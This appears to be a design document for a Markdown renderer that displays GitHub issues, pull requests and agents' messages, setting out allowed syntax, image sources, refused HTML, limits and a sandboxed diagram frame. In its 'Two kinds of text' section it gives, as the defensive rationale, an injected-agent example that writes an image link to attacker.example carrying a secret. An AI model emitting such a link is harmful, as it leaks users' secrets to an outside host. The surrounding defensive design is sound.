# Markdown rendering

Issues, pull requests, their comments, the agents' messages, Markdown files
and instructions are drawn by one renderer of GitHub-flavoured Markdown.
What a text may do depends on who wrote it.

## Two kinds of text

| Kind       | Where                                                                                                 | Remote content                                           |
| ---------- | ----------------------------------------------------------------------------------------------------- | -------------------------------------------------------- |
| `document` | The body and the comments of an issue or a pull request, as written on GitHub, GitLab, Jira or Linear | Images, from GitHub's own image hosts only; map tiles    |
| `chat`     | Messages of agents and users, Markdown files of a workspace, instructions, review comments            | None: an image is a link, a map or a 3D model stays code |

The reason for `chat`: an agent that read a hostile page can be made to
write `![x](https://attacker.example/?secret=...)`. If the browser loaded
that image, the secret would be gone. So nothing an agent wrote ever makes
the browser fetch an address the text chose.

## What is supported

Everything GitHub draws in an issue:

- Headings (with a rule under the first two levels in a document), bold,
  italic, strikethrough, line breaks, escapes, lists, task lists, quotes,
  tables, rules, fenced and indented code with syntax colours and a copy
  button.
- Raw HTML of GitHub's list: `ins`, `sub`, `sup`, `kbd`, `mark`, `details`
  and `summary`, tables with `colspan` and `rowspan`, `p align`, `abbr`,
  `dl`, `ruby` and their like. An HTML comment is not shown.
- Emoji codes (`:rocket:`), alerts (`> [!NOTE]`, `TIP`, `IMPORTANT`,
  `WARNING`, `CAUTION`), footnotes (`[^1]`), links to a section of the same
  text (`[x](#section)`), a colour dot after a colour in inline code
  (`#0969DA`, `rgb(9, 105, 218)`, `hsl(212, 92%, 45%)`).
- Maths: `$...$`, `$$...$$` and a `math` code block, drawn with KaTeX.
- Mermaid diagrams (a `mermaid` code block).
- In a document only: images (`width`, `height`, `align`, a `<picture>` that
  follows the application's theme, a linked image, a broken image falling
  back to its text as a link), a GeoJSON geometry on a map (`geojson`), an
  STL model in a 3D view (`stl`).

A drawing (formula block, diagram, map, model) keeps its source: the code
block shows while it loads and when it cannot be drawn, and "Show source"
switches back to it afterwards.

## References

In a document of GitHub, `#12`, `GH-12`, `owner/repo#12`, a pasted address
of an issue or a pull request, a commit (its SHA alone, `user@SHA` for a
fork's, `owner/repo@SHA` for another repository's) and an `@mention` are
links, exactly where GitHub links them: the application asks GitHub for its own rendering
of the text and uses what it resolved (number 12 opens the pull request
when it is one; a number that names nothing stays text). An issue or pull
request of the session's repository opens in the application; anything else
opens on the provider. A chip's state and title are asked for all the
references of a document in one request, which reads each issue's identity
only (never its body or comments), for the first 30 distinct references;
the others show their number and repository and are resolved when pointed
at, for their preview. Opening an issue that lists a hundred others reads
at most thirty identities. Inline code never links: `` `@name` `` stays code.

Without GitHub's rendering (GitLab, an older server): `#12`, `GH-12` (on
GitHub) and `owner/repo#12` link to the issue page by rule, `!12` to the merge request
on GitLab, and commits and mentions stay text.

## Images

An image of a document is loaded only from the places GitHub itself serves
a body's images from:

| Source                                                         | What it serves                                                        |
| -------------------------------------------------------------- | --------------------------------------------------------------------- |
| `https://camo.githubusercontent.com`                           | GitHub's image proxy: every third-party image, at an address it signs |
| `https://private-user-images.githubusercontent.com`            | Uploads of a private repository, signed by GitHub for five minutes    |
| `https://user-images.githubusercontent.com`                    | Uploads made before 2023                                              |
| `https://github.com/user-attachments/`                         | Uploads since then, as a body writes them                             |
| `https://github-production-user-asset-6210df.s3.amazonaws.com` | Where GitHub redirects that address for a public repository           |

The application never asks a third-party host for an image: that host does
not learn who reads the issue, and the application's
Content-Security-Policy lists these sources and no other. Images are loaded
without a referrer and only when they come near the screen. When a signed
address has expired, the document is read again, once.

Consequences: an image at any other address is shown as a link, and so is
every image of a GitLab, GitHub Enterprise Server, Jira or Linear document
(the policy is not built from configuration). `data:` addresses are refused
everywhere.

## What is refused

- Any element outside the list (`script`, `style`, `iframe`, `object`,
  `form`, `input`, `video`, `audio`, `svg`...): it is shown as the text it
  was written as, so `Array<string>` in a message stays readable.
- Every `style`, `class`, `data-*`, `aria-*` and event attribute. `id` and
  `name` are kept behind a `user-content-` prefix, so they cannot stand for
  an element of the application.
- Any link that is not `http`, `https`, `mailto` or a section of the same
  text. Links to other sites open in a new tab, without a referrer.

## Limits

| What                                  | Limit                                              |
| ------------------------------------- | -------------------------------------------------- |
| A formula                             | 4,000 characters, bounded macro expansion and size |
| Formulas in one text                  | 500                                                |
| Diagrams, maps and models in one text | 24                                                 |
| A Mermaid diagram                     | 20,000 characters, 400 links, 20 seconds           |
| A GeoJSON or STL block                | 400,000 characters                                 |
| A map                                 | 50,000 positions, 5,000 features                   |
| A 3D model                            | 100,000 triangles, ASCII STL                       |

Over a limit, the block stays its source.

## How a diagram is drawn

Mermaid needs inline styles, and a diagram's text can ask it for images and
style sheets from anywhere. So it does not run in the application's page:
the text is sent to the diagram frame (`/diagram-frame.html`), a page with
an opaque origin (no cookie, no storage, no access to the application) and
a policy of its own with no network at all. The frame answers with the size
of the drawing or an error, and nothing else is read from it. It draws
with the application's colours (surfaces, inks and the status hues of the
theme in force), which the application sends with the text.

## The map

A `geojson` block is drawn by the application as vectors; the background
tiles come from OpenStreetMap's standard tile layer
(`https://tile.openstreetmap.org`, credited on the map), which therefore
learns which area is looked at and, as its tile policy asks of a browser,
the application's origin (the origin only, never a page's address). Without network access to it, the geometry
shows on a plain background. TopoJSON and GitHub's styling properties
(`marker-color`...) are not supported.

## Security headers

The policy is one function, `securityHeaders` in
`packages/protocol/src/content-security-policy.ts`, which the server calls
for every answer and the screenshot harness for every page. Its two
policies are written out in `content-security-policy.test.ts`: widening
one is a change of that file.
